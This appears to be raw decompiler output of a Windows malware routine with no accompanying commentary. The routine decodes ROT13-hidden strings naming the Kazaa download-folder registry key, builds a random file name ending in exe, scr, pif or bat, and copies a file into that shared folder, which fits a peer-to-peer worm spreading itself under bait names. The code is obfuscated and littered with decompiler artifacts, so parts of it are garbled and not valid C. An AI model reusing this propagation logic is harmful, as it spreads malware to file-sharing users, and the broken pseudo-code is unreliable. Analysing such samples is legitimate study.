extern char g_4f32a0;  // "e"
extern char g_4f32a8;  // "r"
extern char g_4f32b0;  // "f"
extern char g_4f32b8;  // "t"
extern char g_4f392c;

void VM_1()
{
    int tmp_29;  // tmp #29
    int tmp_1087;  // tmp #1087
    int tmp_111;  // tmp #111
    unsigned int v0;  // [bp-0x1a8]
    int tmp_830;  // tmp #830
    int tmp_897;  // tmp #897
    unsigned int v1;  // [bp-0x1a4]
    unsigned int v2;  // [bp-0x1a0]
    unsigned int v3;  // [bp-0x198]
    unsigned int v4;  // [bp-0x190]
    unsigned int v5;  // [bp-0x18c], Other Possible Types: char *
    unsigned int v6;  // [bp-0x188]
    unsigned int v8;  // [bp-0x184], Other Possible Types: char *, unsigned short
    unsigned short v9;  // [bp-0x182]
    unsigned short v10;  // [bp-0x180]
    char v12;  // [bp-0x170]
    unsigned int v13;  // [bp-0x16c]
    char v14;  // [bp-0x168]
    char v15;  // [bp-0x129]
    char v16;  // [bp-0x128]
    char v17;  // [bp-0x28]
    unsigned int v18;  // [bp-0x8]
    unsigned int v19;  // [bp-0x4]
    char v20;  // [bp+0x0]
    char *v22;  // eax
    unsigned int v23;  // eax
    unsigned int v24;  // eax
    char *v25;  // eax
    unsigned short v26;  // dx
    char *v27;  // eax
    char *v28;  // eax
    unsigned int v29;  // d
    unsigned int v30;  // id
    unsigned int v31;  // ac
    unsigned int v32;  // eax
    unsigned int v33;  // eax
    unsigned int v34;  // eax
    char *v35;  // ecx

    v19 = &v20;
    v18 = 3141592654 ^ &v19;
    v13 = 0x100;
    v22 = GetTickCount();
    srand(v22);
    memset(&v14, NULL, 0x40);
    memset(&v17, NULL, 0x20);
    CiphStr(&v14, "Fbsgjner\\Xnmnn\\Genafsre");
    CiphStr(&v17, "QyQve0");
    memset(&v16, NULL, 0x100);
    v23 = RegOpenKeyExA(0x80000001, &v14, 0, 1, &v12);
    if (!v23)
    {
        v24 = RegQueryValueExA(*((int *)&v12), &v17, NULL, NULL, &v16, &v13);
        if (!v24)
        {
            RegCloseKey(*((int *)&v12));
            if (v16)
            {
                v25 = strlen(&v16);
                v10 = *((char *)(&v15 + v25));
                v9 = (char)v10;
                v26 = ~((char)v9 & (char)v10);
                tmp_29 = (char)v26;
                *((char *)&v26) = (char)v26 + 47;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg Conv(16->8, dx<2>))), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t29, 0x2f<32>, 0x0<32>) | 514 | 0x200000);
                if (*((char *)(&v15 + v25)) == 47)
                {
                    v27 = strlen(&v16);
                    *((char *)(&v15 + v27)) = 92;
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
                }
                v3 = v4;
                v29 = (v3 >> 10 == 1 ? -1 : 1);
                v30 = v3 >> 21 & 1;
                v31 = v3 >> 18 & 1;
                v28 = strlen(&v16);
                tmp_1087 = *((char *)(&v15 + v28));
                *((unsigned short *)&v28) = ~(*((char *)(&v15 + v28)));
                tmp_111 = (char)v28;
                *((char *)&v28) = (char)v28 + 92;
                v9 = (unsigned short)v28;
                v8 = (char)v9;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg (Load(addr=stack_base-388, size=1, endness=Iend_LE) | Load(addr=stack_base-386, size=1, endness=Iend_LE)))), 0x0<32>, 0x0<32>) | 514 | v29 & 0x400 | v30 * 0x200000 & 0x200000 | v31 * 0x40000 & 0x40000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t111, 0x5c<32>, 0x0<32>) | 514 | v29 & 0x400 | v30 * 0x200000 & 0x200000 | v31 * 0x40000 & 0x40000);
                if (tmp_1087 != 92)
                {
                    v2 = v4;
                    v29 = (v2 >> 10 == 1 ? -1 : 1);
                    v30 = v2 >> 21 & 1;
                    v31 = v2 >> 18 & 1;
                    strcat(&v16, "\\");
                }
                v19 = 514 | v29 & 0x400 | v30 * 0x200000 & 0x200000 | v31 * 0x40000 & 0x40000;
                v19 = 514 | v29 & 0x400 | v30 * 0x200000 & 0x200000 | v31 * 0x40000 & 0x40000;
                v32 = rand();
                v5 = v32 & 2147483655;
                if ((v32 & 2147483655) < 0)
                {
                    v8 = (v5 - 1 | ~(7)) + 1;
                    v5 = v8;
                }
                v8 = (&g_4f392c)[v5];
                v33 = strlen(&v16);
                strcpy(&(&v16)[v33], v8);
                strcat(&v16, ".");
                v34 = rand();
                v0 = (~(v34 >> 31) + 1 CONCAT v34) /m 6 >> 32;
                if (!(int)((~(v34 >> 31) + 1 CONCAT v34) /m 6 >> 32))
                {
LABEL_353235303537353534373839303630:
                    strcat(&v16, "ex");
                    v5 = &g_4f32a0;
                }
                else
                {
                    v8 = ~(v0) + 1;
                    v6 = v8;
                    tmp_830 = v8;
                    v8 = ~(v6 & v8);
                    v0 = v8;
                    if (!~(v6 & tmp_830))
                        goto LABEL_353235303537353534373839303630;
                    v8 = ~(~(v0) + 1);
                    v1 = v8;
                    if (v0 != 1)
                    {
                        v8 = ~(v1) + 1;
                        v6 = v8;
                        tmp_897 = v8;
                        v8 = ~(v6 & v8);
                        v1 = v8;
                        if (~(v6 & tmp_897))
                        {
                            if (v1 != 1)
                            {
                                strcat(&v16, "ba");
                                v5 = &g_4f32b8;
                                goto LABEL_353337303939323534313532363130;
                            }
                            else
                            {
                                strcat(&v16, "pi");
                                v5 = &g_4f32b0;
                                goto LABEL_353337303939323534313532363130;
                            }
                        }
                    }
                    strcat(&v16, "sc");
                    v5 = &g_4f32a8;
LABEL_353337303939323534313532363130:
                }
                strcat(&v16, v5);
                CopyFileA(v35, &v16, 1);
            }
        }
    }
    return;
}
